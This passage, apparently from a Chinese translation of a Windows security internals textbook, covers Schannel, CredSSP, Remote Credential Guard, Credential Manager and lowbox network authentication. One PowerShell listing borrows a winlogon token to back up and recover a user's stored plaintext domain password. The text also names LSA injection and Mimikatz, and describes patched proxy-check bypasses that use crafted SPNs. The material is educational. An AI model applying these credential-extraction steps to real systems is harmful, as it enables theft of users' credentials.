-Size $client.StreamHeaderSize
PS> $data = New-LsaSecurityBuffer -Type Data -Byte 0, 1, 2, 3
PS> $trailer = New-LsaSecurityBuffer -Type StreamTrailer
-Size $client.StreamTrailerSize
PS> $empty = New-LsaSecurityBuffer -Empty
PS> $bufs = $header, $data, $trailer, $empty
❷ PS> Protect-LsaContextMessage -Context $client -Buffer $bufs -NoSignature
❸ PS> $msg = $header, $data, $trailer | ConvertFrom-LsaSecurityBuffer
PS> $msg_token = Get-LsaAuthToken -Context $client -Token $msg
PS> Format-LsaAuthToken $msg_token
SChannel Record 0
❹ Type    : ApplicationData
Version : 3.3
Data    :
          00 01 02 03 04 05 06 07 08 09 0A 0B 0C 0D 0E 0F  - 0123456789ABCDEF
-----------------------------------------------------------------------------
00000000: 00 00 00 00 00 00 00 01 C7 3F 1B B9 3A 5E 40 7E  - .........?..:^@~
00000010: B0 6C 39 6F EC DA E7 CC CC 33 C2 95              - .l9o.....3..

❺ PS> $header = New-LsaSecurityBuffer -Type Data -Byte $msg
PS> $data = New-LsaSecurityBuffer -Empty
PS> $trailer = New-LsaSecurityBuffer -Empty
PS> $empty = New-LsaSecurityBuffer -Empty
PS> $bufs = $header, $data, $trailer, $empty
❻ PS> Unprotect-LsaContextMessage -Context $server -Buffer $bufs -NoSignature
PS> ConvertFrom-LsaSecurityBuffer $data | Out-HexDump
00 01 02 03
```


*代码清单 15-9：加密和解密应用程序数据*

安全通道要求将四个缓冲区传递给`Protect-LsaContextMessage`命令❶。第一个缓冲区用于TLS记录头。它需要是`StreamHeader`类型，并且大小应通过上下文的`StreamHeaderSize`属性查询。

第二个缓冲区用于要加密的数据，必须是`Data`类型。该缓冲区有最大允许大小，您可以使用`StreamMaxMessageSize`属性查询。最大大小通常为16KB，因此我们这里使用的4字节应远在限制之内。如果要加密的应用程序数据大于最大大小，您需要将数据分割成更小的部分。

第三个缓冲区将包含流尾部，必须是`StreamTrailer`类型，大小为`StreamTrailerSize`。最后一个缓冲区是空的。安全通道包似乎不使用该缓冲区存储任何内容，但您必须传递它，否则调用将失败。

现在，我们可以通过将所有四个缓冲区传递给`Protect-LsaContextMessage`命令来加密数据❷。需要注意的重要一点是，您还应该传递`NoSignature`参数。任何生成的签名都将是生成的协议数据的一部分，不会单独返回，因此命令无需自动处理签名。

加密的结果是，头、数据和尾部缓冲区被填充了传输应用程序数据到服务器所需的数据。我们需要使用`ConvertFrom-LsaSecurityBuffer`命令将缓冲区连接在一起❸。在这种情况下，我们已经知道生成的数据是TLS记录，因此可以使用认证上下文命令来检查其结构。我们可以看到记录类型现在是`ApplicationData`❹，而在代码清单 15-6中记录类型是`Handshake`。使用`ApplicationData`表示这是一个加密的数据记录。

现在我们需要在服务器上解密数据。为此，我们再次需要四个缓冲区；然而，它们的配置略有不同。对于解密，我们必须将整个TLS记录放在第一个缓冲区中，类型为`Data`❺。接下来的三个缓冲区可以为空；它们将在解密过程中被填充为消息的相应部分。

我们将缓冲区传递给`Unprotect-LsaContextMessage`命令，再次指定`NoSignature`参数，因为签名是协议的一部分❻。检查原本为空的数据缓冲区时，我们现在发现它已被填充为原始的未加密数据。

这些示例让 Schannel 看起来比较容易使用，但实际应用中的处理过程更加复杂。例如，应用程序还需要处理用于报告连接问题的带外警报。为应用程序添加 TLS 支持时，通常建议使用现有的封装类，例如 .NET 提供的 `SslStream`；只有在这些类未提供所需功能时，才需要考虑直接使用底层接口。

默认情况下，TLS协议在安全通道连接中仅验证服务器，使用X.509证书；然而，服务器可以请求客户端也提供有效证书以供验证。若要要求客户端发送证书，请在创建服务器认证上下文时指定`MutualAuth`请求属性。默认情况下，安全通道会尝试在客户端上为用户查找合适的证书，但您可以通过在生成客户端凭据时设置显式证书来覆盖此搜索。

服务器可以使用服务器认证上下文上的相同`RemoteCertificate`属性查询客户端证书。请注意，Schannel 负责执行 TLS 握手中适用的证书链和协议验证；但证书通过链验证，并不自动意味着它代表了某个特定的 Windows 用户，也不自动授予该用户应用访问权限。服务器应用仍需根据证书主题、SAN、EKU、证书映射策略及业务规则决定如何将客户端证书映射到安全主体，并检查该主体是否有权使用服务。若应用请求了 `ManualCredValidation`，则必须自行完成服务端证书验证；不能把示例中跳过验证的设置用于生产环境。

#### CredSSP

最后要介绍的安全包是*凭据安全支持提供程序（Credential Security Support Provider，CredSSP）*。它由 Microsoft 开发，最初旨在提高 Windows 远程桌面连接的安全性。图 15-2 展示了早期远程桌面的实现方式。



![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure15-2.webp)

图 15-2：早期远程桌面的实现方式

在早期实现中，用户通过远程桌面客户端连接服务器❶。RDP 服务器随后为用户创建 LogonUI，显示标准的 Windows 登录界面，并通过 RDP 将该界面呈现给客户端。用户在 LogonUI 中输入用户名和密码❷，服务器再按照第 12 章介绍的交互式身份验证流程验证用户凭据❸，并为用户创建桌面。

这种早期远程桌面流程存在几个问题。首先，服务器在显示 LogonUI 之前尚未验证用户凭据，未认证连接就可能触发较昂贵的会话与登录界面创建，增加拒绝服务风险。其次，登录界面和凭据输入发生在远程会话中，用户需要确认自己连接的是预期服务器，否则可能被诱导向恶意主机输入凭据。

微软引入网络级身份验证（Network Level Authentication，NLA）来改变这一顺序。NLA 从 Windows Vista 开始提供，在启动完整桌面会话前，先通过 CredSSP 完成用户身份验证；只有认证成功后，服务器才继续创建交互式桌面。它降低了未认证连接造成的资源消耗，并把认证阶段前移。但 NLA 不等于“不向服务器交付凭据”：传统 CredSSP 会在认证后将用户凭据委派给目标服务器，以支持后续单点登录。目标服务器因此必须被视为可信的凭据接收方。

CredSSP 包实现了 NLA。它先通过 Schannel 建立 TLS 加密通道，再使用 SPNEGO 协商 Kerberos 或 NTLM 完成相互身份验证，并将该认证上下文绑定到 TLS 通道。这里 TLS 主要充当加密传输管道；CredSSP 的对端身份验证依赖内部的 SPNEGO/GSS 机制，而不是简单地把 TLS 证书验证等同于用户身份验证。认证完成后，CredSSP 才会委派用户凭据。图15-3展示了使用NLA连接到远程桌面服务器的概述。



![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure15-3.webp)

图 15-3：使用网络级身份验证的远程桌面连接

首先，用户不是立即建立连接，而是向远程桌面客户端提供其凭据❶。这通常包括他们用于远程服务器的用户名和密码。

客户端随后使用 CredSSP 与远程服务器建立连接，并通过 TLS 保护网络流量❷。服务器设置相应的 CredSSP 认证上下文。随后，CredSSP 使用 SPNEGO 协商现有网络认证协议（通常为 Kerberos，也可以是 NTLM）来验证通信双方，并把该安全上下文绑定到 TLS 通道❸。TSSSP 是终端服务场景中的安全支持层，不是取代 Kerberos 或 NTLM 的另一种密码学认证协议。如果认证失败，服务器可以在创建昂贵的桌面环境之前关闭连接。

网络身份验证完成后，服务器似乎就可以直接为用户创建桌面，但远程桌面还需要考虑一个问题：通常，使用 NTLM 或 Kerberos 等协议进行网络身份验证时，服务器上的登录会话只能访问本地资源，因为用户凭据仍然保存在客户端计算机上。这就是第 13 章讨论 NTLM 域网络身份验证时提到的“双跳问题（Double-Hop Problem）”。

如果远程桌面用户仅访问服务器上的本地资源，这种行为是可行的。但使用远程桌面时，用户通常期望能够对网络上的其他机器执行单点登录，以便从该远程桌面会话中继续工作。为解决单点登录问题，客户端的CredSSP上下文将用户的凭据委托给服务器❹。它使用网络认证中协商的会话密钥对这些凭据进行加密。

CredSSP 会在 TLS 通道内使用 SPNEGO/GSS 保护凭据数据，并结合 TLS 会话密钥提供传输中的双层保护。但必须明确：目标服务器本身就是凭据的预期接收方，它持有对应的 SPNEGO 安全上下文，因此能够解密并取得委派凭据。CredSSP 不是 Kerberos 约束委派，也不会只交付一张受限服务票据；它会把用户的完整凭据（例如密码，或智能卡相关 PIN/凭据材料）交给目标服务器。服务器可以使用这些凭据访问其他网络资源。因此，TLS 和 SPNEGO 能防止网络中的旁观者读取或篡改凭据，却不能保护凭据免受目标服务器本身或已控制该服务器的攻击者窃取。参见 [Microsoft：Credential Security Support Provider](https://learn.microsoft.com/en-us/windows/win32/secauthn/credential-security-support-provider) 和 [MS-CSSP：Security Considerations for Implementors](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-cssp/57c0f867-a053-4c11-b47f-dff91c647405)。

一旦服务器取得了凭据，就可以用它们向其他网络服务进行身份验证，这正是 CredSSP 能解决远程会话“双跳”问题的原因，也是它带来额外凭据暴露风险的原因。客户端应通过凭据委派组策略限制允许接收凭据的目标 SPN，绝不能把任意远程主机都视为可信目标。

启用 Credential Guard 后，CredSSP 不能再像普通场景那样使用保存的或单点登录（SSO）凭据完成委派；用户仍可显式提供凭据，但这仍会把凭据交给远程主机，不能视为安全替代方案。Microsoft 不建议在可使用 Kerberos 约束委派或 RBCD 的场景中优先采用 CredSSP。参见 [Microsoft：Credential Guard considerations](https://learn.microsoft.com/en-us/windows/security/identity-protection/credential-guard/considerations-known-issues)。

CredSSP 虽然最初是为远程桌面连接设计的，但也可用于其他需要凭据委托的场景。例如，PowerShell 远程处理使用的 Windows 远程管理（WinRM）协议也支持 CredSSP，使远程 PowerShell 会话能够使用客户端委托的凭据访问其他网络系统。

本节不再单独展示 CredSSP 的使用示例，因为从通信过程来看，它与前面介绍 Schannel 时看到的 TLS 连接有许多相似之处。接下来，我们讨论其他尚未涉及的身份验证机制。

### 远程凭据保护与受限管理模式

CredSSP 的主要风险在于：目标服务器会收到可重复使用的用户凭据。如果该服务器已经被入侵，攻击者可能在凭据交付后从服务器进程或 LSASS 相关上下文中窃取这些凭据，并在用户断开连接后继续使用。因此，NLA 提前验证用户，并不能消除 CredSSP 的凭据委派风险。

Windows 提供了远程凭据保护（Remote Credential Guard）来降低这种风险。它仅支持 Kerberos：客户端不会把用户的密码或可导出的长期凭据交给远程主机，而是通过 RDP 的认证重定向通道，将远程主机需要的 Kerberos 认证请求转回客户端处理。客户端代表当前用户向 KDC 取得服务票据，再把必要的票据响应交给远程会话使用。远程主机因此可以在会话期间访问其他 Kerberos 服务，但不会获得用户 TGT 的长期密钥或完整密码。

这种票据请求通道只在 RDP 会话存续期间可用；会话断开后，远程主机不能继续要求客户端为新的服务请求签发票据。远程主机上已经建立的安全上下文或现存连接则可能继续存活到其自身结束，不能把断开 RDP 连接理解为自动撤销所有已建立的访问。

Remote Credential Guard 有明确的部署边界：客户端和目标主机必须能使用 Kerberos；它不允许回退到 NTLM。它只支持 RDP 的直接连接，不支持经由 Remote Desktop Gateway 或 Connection Broker 的连接；客户端需要使用受支持的 Windows Remote Desktop 应用，目标主机必须加入 Active Directory 域。该功能也不支持需要设备声明的复合身份验证场景。远程主机还必须允许将不可导出的凭据委派回客户端设备。具体要求见 [Microsoft：Remote Credential Guard](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard)。

您需要在域和客户端策略中完成相应设置才能启用远程凭据保护。本节不展开部署步骤；如果该功能已启用，可以通过以下命令行在远程桌面客户端中使用它：

```
PS> mstsc.exe /remoteGuard
```

第二个功能是受限管理模式（Restricted Admin mode）。它同样不把用户的网络凭据委派到远程主机，但与 Remote Credential Guard 不同，它不会让远程会话继续代表用户向其他计算机进行单点登录。远程会话访问网络资源时使用远程主机自己的计算机身份，而不是用户身份；因此它适合需要在被管理主机本地执行管理操作、但不希望把管理员凭据交给该主机的场景。该模式通常要求用户属于远程主机的本地 Administrators 组。

要启用受限管理模式，首先在*HKLM\System\CurrentControlSet\Control\Lsa*中添加一个名为DisableRestrictedAdmin的DWORD注册表键值，并将其设置为0。然后，您可以在执行客户端时通过以下命令行启用该模式：

```
PS> Mstsc.exe /RestrictedAdmin
```

这两种模式的身份与单点登录行为不同，不能合并理解：Remote Credential Guard 允许远程会话在连接期间代表用户访问其他 Kerberos 服务，但认证请求由客户端处理，用户凭据不保存在远程主机；Restricted Admin 不允许远程会话以用户身份对其他网络资源执行 SSO，而是使用远程主机自己的计算机身份。两者都避免把用户的可复用密码交给目标主机，但提供的远程访问能力不同。

| 模式 | 用户凭据是否交给远程主机 | 访问第二跳资源时的身份 | 主要限制 |
| --- | --- | --- | --- |
| 传统 CredSSP | 是，目标主机可取得完整凭据 | 用户身份 | 目标主机必须可信；可被攻陷的服务器可能窃取凭据 |
| Remote Credential Guard | 否 | 用户身份，由客户端代理 Kerberos 请求 | 仅 Kerberos、仅 RDP 直连；不支持 NTLM 回退 |
| Restricted Admin | 否 | 远程主机计算机身份 | 不提供用户身份的第二跳 SSO；通常要求远程主机本地 Administrators 权限 |

### 凭据管理器

使用远程桌面时，用户可能需要在每次连接时重新输入密码。之所以需要提供账户密码，是为了让用户在远程桌面会话中继续使用单点登录。不过，LSA 提供了保存账户凭据的功能，使系统可以在后续身份验证时重复使用这些凭据，而无需用户再次输入。远程桌面连接对话框中的“记住我”复选框就是这一功能的应用场景，如图 15-4 所示。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure15-4.webp)

图 15-4：输入并保存凭据

如果选中该复选框并成功完成身份验证，下次打开连接对话框并选择相应服务器时，界面会发生一些变化，如图 15-5 所示。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure15-5.webp)

图 15-5：已保存凭据的连接对话框

此时，对话框会提供编辑或删除该服务器已保存凭据的选项。

客户端直接将用户密码存储到磁盘文件虽然简单，但不够安全。因此，它使用了LSA提供的一项服务，即*凭据管理器*。该服务可以存储域密码以便重复使用，尽管微软并不推荐这种做法。为了演示凭据是如何存储的，代码清单 15-10首先使用Get-Win32Credential PowerShell命令（该命令调用CredRead Win32 API）来读取远程桌面客户端的凭据。

```
PS> Get-Win32Credential "TERMSRV/primarydc.domain.local" DomainPassword |
Format-Table UserName, Password
UserName                 Password
--------                 --------
MINERAL\Administrator
```

*代码清单 15-10：获取远程桌面客户端的凭据*

凭据按目标名称存储，对于域凭据，目标名称是服务的SPN（本例中为TERMSRV/primarydc.domain.local）。查找凭据时，还需要指定类型，本例中为DomainPassword。

这里，我们格式化输出以仅显示用户名和密码。但您可能会注意到一个问题：密码列为空。这是服务的有意行为。如果凭据代表域密码，则除非调用者在LSA进程内运行，否则不会返回密码。

这种行为对其预期用途是合适的：用于在LSA内部运行的安全包。例如，CredSSP可以根据SPN检查用户是否有针对目标远程桌面服务的凭据，并使用它读取用户密码以自动认证。该服务将凭据存储在用户配置文件中的各个文件中，如代码清单 15-11所示。

```
PS> ls "$env:LOCALAPPDATA\Microsoft\Credentials" -Hidden
    Directory: C:\Users\alice\AppData\Local\Microsoft\Credentials
Mode    LastWriteTime         Length Name
----    -------------         ------ ----
-a-hs-  5/17      10:15 PM    4076   806C9533269FB8C19A759596441A2ECF
-a-hs-  5/17       9:49 PM    420    B5E4F2A09B2613B8305BA6A43DC15D1F
-a-hs-  5/6        6:33 PM    11396  DFBE70A7E5CC19A398EBF1B96859CE5D
-a-hs-  5/17       3:56 PM    1124   E05DBE15D38053457F3523A375594044
```

*代码清单 15-11：查看用户的凭据文件*

每个文件都通过数据保护API（DPAPI）使用每用户密钥加密，这我在第10章中提到过。这意味着我们应该能够使用DPAPI通过.NET的ProtectedData类解密自己的凭据文件。代码清单 15-12枚举当前用户的凭据文件，并尝试使用ProtectedData解密每个文件。

```
PS> Add-Type -AssemblyName "System.Security"
PS> ls "$env:LOCALAPPDATA\Microsoft\Credentials" -h | ForEach-Object {
    $ba = Get-Content -Path $_.FullName -Encoding Byte
    [Security.Cryptography.ProtectedData]::Unprotect($ba,$null,"CurrentUser")
}
Exception calling "Unprotect" with "3" argument(s): "The data is invalid."
--snip--
```

*代码清单 15-12：尝试解密用户的凭据文件*

不幸的是，每个文件都返回相同的错误：数据无效。虽然文件是使用用户的DPAPI密钥加密的，但LSA在二进制数据中设置了一个特殊标志，指示只有LSA中运行的代码才能解密。

有多种方法可以成功解密这些文件：例如，您可以将代码注入LSA进程并从那里解密，或者使用用户密码和SECURITY数据库注册表键中的值派生DPAPI密钥，然后自行解密。如果您想走后者路线，我建议查看现有工具，如Mimikatz，它已经实现了此功能。

Windows Vista 引入了解密文件的另一种方法。一个特殊的令牌特权，`SeTrustedCredmanAccessPrivilege`，允许进程在访问特定凭据管理器 API 时被 LSA 视为受信任的。这些特定 API 中最有趣的是 `CredBackupCredentials`，它可以将用户的所有凭据备份到一个文件中，该文件日后可用于恢复凭据（如有需要）。备份还包含任何受保护的密码值。

代码清单 15-13 展示了如何从凭据管理器备份用户的凭据。您必须以管理员身份运行这些命令，因为您需要访问特权进程以获取带有 `SeTrustedCredmanAccessPrivilege` 的令牌，该特权仅授予特定类型的进程。




```
PS> Enable-NtTokenPrivilege SeDebugPrivilege
❶ PS> $token = Use-NtObject($ps = Get-NtProcess -Name "winlogon.exe"
-Access QueryLimitedInformation) {
    $p = $ps | Select-Object -First 1
    Get-NtToken -Process $p -Duplicate
}
❷ PS> $user_token = Get-NtToken
PS> $ba = Invoke-NtToken -Token $token {
  ❸ Enable-NtTokenPrivilege SeTrustedCredmanAccessPrivilege
    Backup-Win32Credential -Token $user_token
}
❹ PS> Select-BinaryString -Byte $ba -Type Unicode |
Select-String "^Domain:" -Context 0, 2
> Domain:target=TERMSRV/primarydc.mineral.local
  MINERAL\Administrator
  Passw0rd10
```


*代码清单 15-13：从凭据管理器备份用户的凭据*

我们首先打开特权的 Winlogon 进程，并复制其主令牌 ❶。接下来，我们获取要备份的用户令牌的副本，在本例中为当前进程令牌 ❷。然后，我们可以模拟从 Winlogon 复制的令牌 ❸，启用 `SeTrustedCredmanAccessPrivilege`，并调用 `Backup-Win32Credential` PowerShell 命令，该命令调用底层的 `CredBackupCredentials` API。

该命令返回包含备份的字节数组。该字节数组采用专有格式，因此我们选择其所有 Unicode 字符串，并查找以字符串 `Domain:` 开头的字符串 ❹。我们可以看到存储的远程桌面服务凭据，包括名称和密码。

凭据管理器是存储供 LSA 安全包（如 NTLM、Kerberos 和 CredSSP）使用的凭据的更好位置，而不是用户可访问的文件。然而，这并不意味着您应该使用它。虽然披露凭据需要一些工作，但像任何保护机制一样，它必须在某个时刻提供未加密的值，攻击者随后可以提取这些值。

### 附加请求属性标志

在创建客户端或服务器身份验证上下文时，您可以指定一组请求属性标志来改变身份验证的行为。在前面的章节中，我们已经看到了对签名和密封、以及委派和相互身份验证的支持。尽管如此，还是值得强调一下Kerberos和NTLM支持的其他几个标志。

#### 匿名会话

如果您不知道目标服务器上的用户账户怎么办？SSPI支持*匿名会话*的概念，也称为*NULL会话*。在匿名会话中，进行身份验证的用户不需要任何凭据来生成身份验证令牌。服务器将照常处理身份验证，但会为*ANONYMOUS LOGON*用户生成一个令牌。这允许网络协议始终要求身份验证，简化协议，然后基于已认证用户的身份来强制访问控制。您可以在创建客户端身份验证上下文时，通过使用NullSession请求属性标志来指定匿名会话，如代码清单 15-14所示。




```
PS> $client = New-LsaClientContext -CredHandle $credout
-RequestAttribute NullSession
```


*代码清单 15-14：添加NullSession请求属性标志*

如果您随后执行本地NTLM网络身份验证，应该会注意到NTLM AUTHENTICATE令牌中的变化，如代码清单 15-15所示。




```
<NTLM AUTHENTICATE>
❶ Flags      : Unicode, RequestTarget, NTLM, Anonymous,...
Workstation: GRAPHITE
❷ LM Response: 00
NT Response:
Version    : 10.0.18362.15
MIC        : 3780F9F6EC815DD34BA8A643162DC5FC

PS> Format-NtToken -Token $token
❸ NT AUTHORITY\ANONYMOUS LOGON
```


*代码清单 15-15：匿名会话中的NTLM AUTHENTICATE令牌*

NTLM AUTHENTICATE令牌设置了Anonymous标志❶。此外，LM响应是单个零字节，NT响应缺失❷。查询进程的Token对象显示它是匿名用户的❸。

在Kerberos中，匿名身份验证令牌看起来与NTLM的类似，如代码清单 15-16所示。




```
<KerberosV5 KRB_AP_REQ>
Options         : None
<Ticket>
Ticket Version  : 0
ServerName      : UNKNOWN -
Realm           :
Encryption Type : NULL
Key Version     : 0
Cipher Text     :
00000000: 00
<Authenticator>
Encryption Type : NULL
Key Version     : 0
Cipher Text     :
00000000: 00
```


*代码清单 15-16：发送匿名Kerberos AP-REQ消息*

客户端发送一个AP-REQ消息，其中包含的票据和认证器值均为空。如果您在网络捕获中看到此消息，可以确定客户端正在建立匿名会话。

#### 身份令牌

当您执行网络身份验证时，最终的Token对象是一个模拟级别的令牌。如果服务器能够通过第4章中描述的模拟检查，它现在就可以访问该用户的资源。如果我们不希望服务器能够使用我们的身份来访问资源怎么办？在这种情况下，我们可以指定Identify请求属性标志，如代码清单 15-17所示，以允许服务器仅接收一个标识级别的模拟令牌，而不是完整的模拟级别令牌。




```
PS> $client = New-LsaClientContext -CredHandle $credout -RequestAttribute Identify
```


*代码清单 15-17：添加Identify请求属性标志*

这将阻止服务器使用我们的身份来访问资源，但仍允许它检查谁已通过身份验证。如果我们随后重新运行身份验证，应该会注意到NTLM AUTHENTICATE令牌中的变化，如代码清单 15-18所示。




```
<NTLM AUTHENTICATE>
❶ Flags      : Unicode, RequestTarget, NTLM, Identity,...
--snip--

PS> Format-NtToken -Token $token -Information
TOKEN INFORMATION
-----------------
Type       : Impersonation
❷ Imp Level  : Identification
```


*代码清单 15-18：检查NTLM AUTHENTICATE令牌中的标志并显示所创建令牌的模拟级别*

NTLM AUTHENTICATE令牌的标志现在包含一个Identity标志❶。这向服务器表明客户端希望仅允许使用标识级别的令牌。当我们从服务器身份验证上下文获取令牌并格式化它时，可以看到模拟级别确实设置为标识❷。

与NullSession一样，Identify请求属性标志也适用于Kerberos。代码清单 15-19显示，指定此标志会导致在AP-REQ认证器的GSSAPI校验和字段中设置Identity标志。




```
<Authenticator>
--snip--
Checksum        : GSSAPI
Channel Binding : 00000000000000000000000000000000
Context Flags   : Identity
```


*代码清单 15-19：AP-REQ GSSAPI校验和中的Identity标志*

### 使用低盒令牌进行网络认证

当进程使用低盒令牌（如第4章所述）运行时，LSA会对网络认证的使用施加限制。这是为了增加沙盒应用滥用网络认证以获取用户登录会话凭据，进而访问其资源的难度。

然而，如果低盒进程能够创建客户端认证上下文，则仅在以下三种场景下可以生成认证令牌：

- 使用具有企业认证能力的登录会话凭据
- 使用登录会话凭据向已知的Web代理进行认证
- 使用显式凭据，例如用户名和密码

下面我们逐一讨论这些场景。

#### 使用企业认证能力进行认证

*企业认证能力*，由SID S-1-15-3-8表示，可以在创建低盒令牌时授予。具备此能力后，低盒进程可以使用用户的登录会话凭据生成任何受支持的网络认证令牌，如NTLM或Kerberos，且不受限制。

企业认证能力旨在供企业在其内部应用程序中使用。在企业之外，低盒进程的主要部署方式是通过Microsoft应用商店，而该商店在应用程序提交指南中限制了此能力的使用。如果您向Microsoft商店提交使用企业认证能力的应用程序，则必须通过额外审查，并可能被拒绝。但是，如果您出于测试目的在商店应用之外创建低盒令牌，则没有限制，如代码清单 15-20所示。

```
PS> $cred = New-LsaCredentialHandle -Package "Negotiate" -UseFlag Outbound
PS> $sid = Get-NtSid -PackageName "network_auth_test"
❶ PS> Use-NtObject($token = Get-NtToken -LowBox -PackageSid $sid) {
    Invoke-NtToken $token {New-LsaClientContext -CredHandle $cred}
}
❷ Exception calling ".ctor" with "5" argument(s): "(0x80090304) - The Local
Security Authority cannot be contacted"

PS> $cap = Get-NtSid -KnownSid CapabilityEnterpriseAuthentication
❸ PS> Use-NtObject($token = Get-NtToken -LowBox -PackageSid $sid
-CapabilitySid $cap) {
  ❹ $auth = Invoke-NtToken $token {New-LsaClientContext -CredHandle $cred}
    Format-LsaAuthToken $auth
}
<SPNEGO Init>
Mechanism List    :
1.3.6.1.4.1.311.2.2.10         - NTLM
1.2.840.48018.1.2.2            - Microsoft Kerberos
--snip--
```

*代码清单 15-20：测试低盒企业认证能力*

我们首先创建一个不带该能力的低盒令牌对象❶。当我们使用`New-LsaClientContext`创建客户端认证上下文时，会收到错误❷。此错误来自`InitializeSecurityContext` API，PowerShell在后台调用该API。接下来，我们创建带有该能力的低盒令牌❸。这次，我们可以成功创建客户端认证上下文并格式化客户端认证令牌❹。

#### 向已知的Web代理进行认证

低盒进程可以生成用于Web代理认证的令牌，Web代理通常要求域用户能够访问互联网。为支持此用例，如果目标名称设置为已批准代理服务器的地址，则可以使用用户的登录会话凭据执行网络认证。

例如，假设目标名称为`HTTP/proxy.mineral.local`。系统管理员必须通过组策略或使用*代理自动配置（PAC）*脚本配置代理地址，以确保具有任意代理配置的Web请求不会通过LSA的检查。代码清单 15-21演示了使用Web代理目标名称来允许网络认证。您必须已配置系统Web代理，此脚本才能正常工作。

```
PS> $cred = New-LsaCredentialHandle -Package "NTLM" -UseFlag Outbound
❶ PS> $client = New-Object System.Net.WebClient
PS> $proxy = $client.Proxy.GetProxy("http://www.microsoft.com").Authority
❷ PS> $target = "HTTP/$proxy"
PS> $target | Write-Output
HTTP/192.168.0.10:1234

PS> $sid = Get-NtSid -PackageName "network_auth_test"
❸ PS> Use-NtObject($token = Get-NtToken -LowBox -PackageSid $sid) {
  ❹ $client = Invoke-NtToken $token {
        New-LsaClientContext -CredHandle $cred -Target $target
    }
    Format-LsaAuthToken $client
}
<NTLM NEGOTIATE>
Flags: Unicode, Oem, RequestTarget, NTLM, AlwaysSign,...
```

*代码清单 15-21：测试低盒Web代理认证*

首先，我们使用`WebClient` .NET类查询代理设置❶。然后，我们使用HTTP服务类和代理地址构建目标SPN❷。

接下来，我们创建低盒令牌❸。请注意，我们未指定企业认证能力。我们创建客户端认证上下文并使用目标SPN❹。初始认证成功，我们可以向目标代理执行客户端认证。

此代理认证路径依赖 LSA 与服务端共同检查目标服务名称。低盒进程为代理 SPN 生成认证令牌后，应该只把它发送给该代理；如果把它转发到 SMB 服务，服务端应通过 EPA/目标服务绑定检查发现 SPN 与本服务不匹配。对于 Kerberos，SPN 还决定 KDC 为票据选择的服务密钥；如果票据被发送给错误的服务，该服务通常无法使用自己的密钥解密票据。这里的保护不是由 IP 地址本身提供，而是由目标服务身份与认证上下文的绑定提供。

#### 使用显式凭据进行认证

最后一个选项，如代码清单 15-22所示，是在创建提供给客户端认证上下文的凭据句柄时指定显式凭据。

```
PS> $cred = New-LsaCredentialHandle -Package "Negotiate" -UseFlag Outbound
-ReadCredential
UserName: user
Domain: GRAPHITE
Password: ********

PS> $sid = Get-NtSid -PackageName "network_auth_test"
PS> Use-NtObject($token = Get-NtToken -LowBox -PackageSid $sid) {
    Invoke-NtToken $token {
    ❶ $c = New-LsaClientContext -CredHandle $cred -Target "CIFS/localhost"
      Format-LsaAuthToken $c
    }
}
<NTLM NEGOTIATE>
Flags: Unicode, Oem, RequestTarget, NTLM, AlwaysSign,...
```

*代码清单 15-22：使用显式凭据初始化客户端认证上下文*

要初始化客户端身份验证上下文，你仍需提供目标SPN❶。不过，无需指定已知代理，因为目标可以是任何服务或主机。在此例中，我们指定CIFS/localhost SPN。

在低盒令牌沙箱中，你可以充当网络身份验证的服务器，因为有可能为不同用户获取令牌对象。然而，除非令牌的用户与调用者的用户及低盒包SID完全匹配，否则返回的令牌被设置为标识级别，这防止了其被滥用以提升权限。模拟级别的限制甚至适用于低盒令牌具有企业身份验证能力的情况，因为这仅授予对客户端身份验证上下文的访问权限。

绕过代理检查

微软对代理身份验证能力要求的这些绕过方式记录得非常不充分。对于几乎没有官方文档的安全功能，问题在于很少有开发者知道它们的存在，因此它们没有得到应有的严格测试，尤其是在异常边缘情况下。在理想世界中，微软会为代理检查功能实施全面的安全测试，但遗憾的是，我们并不生活在这样的世界中。

在为本书研究代理检查时，我逆向工程了其在LSA中的实现，并注意到如果目标名称不是代理，身份验证过程会继续，但LSA会为安全包设置一个标志，指示其必须使用显式提供的凭据。正如我们在第13章中介绍NTLM时所看到的，可以为当前用户提供用户名和域，但将密码留空；在这种情况下，安全包将使用登录凭据中的密码。

如果仅指定用户名和域，而将密码留空，旧版 NTLM 安全包会把该请求视为显式凭据请求，却仍可能从默认登录会话取得凭据材料。历史上，这一边界处理不一致曾使低盒进程绕过代理目标限制，使用当前用户的网络凭据访问不应允许的资源。

这不是受支持的 LowBox 网络认证行为，而是 Windows LSASS 中已修复的实现漏洞。相关问题包括 CVE-2020-1509，以及后续修复的 CVE-2020-17162；Microsoft 的安全更新改变了 LSASS 对特制认证请求的处理方式，Project Zero 将后续问题标记为已修复。现代系统应安装受支持的安全更新，不能把这段逆向分析当作当前 Windows 的通用绕过方法。这里保留该案例，是为了说明 LSA 如何将“目标名称来自可信代理配置”与“凭据句柄是否真正包含显式凭据”结合检查，以及为什么这类边界必须由安全包和 LSA 一致执行。参见 [CVE-2020-1509](https://www.cve.org/CVERecord?id=CVE-2020-1509)、[Project Zero：AppContainer Enterprise Authentication Capability Bypass](https://project-zero.issues.chromium.org/issues/42451141) 和 [CVE-2020-17162](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2020-17162)。

最初的修复并未覆盖所有边界情况。后续研究又发现目标名称解析和代理检查存在另一处实现缺陷。回顾第 13 章，目标名称可以采用由服务类、实例名称和可选服务名称组成的 SPN 格式。旧版 LSA 的解析和检查代码存在两个问题：

- 它未验证服务类是否为HTTP或HTTPS。
- 它检查的是服务名称是否为代理地址，而非实例名称。

未验证服务类，允许目标名称引用其他服务，例如 `CIFS`，从而把认证发送给 SMB 服务器。研究者构造了形如 `CIFS/fileserver.domain.com/proxy.domain.com` 的目标名称：代理检查错误地把末尾的服务名称当成代理地址，而 SMB 服务实际使用的是前面的服务类和实例名称。这样，名称可以通过代理检查，却被另一种服务解释。微软随后修复了这类解析绕过；该问题与前述代理认证能力绕过一起，说明 LSA 必须以一致的 SPN 解析规则执行代理目标限制。

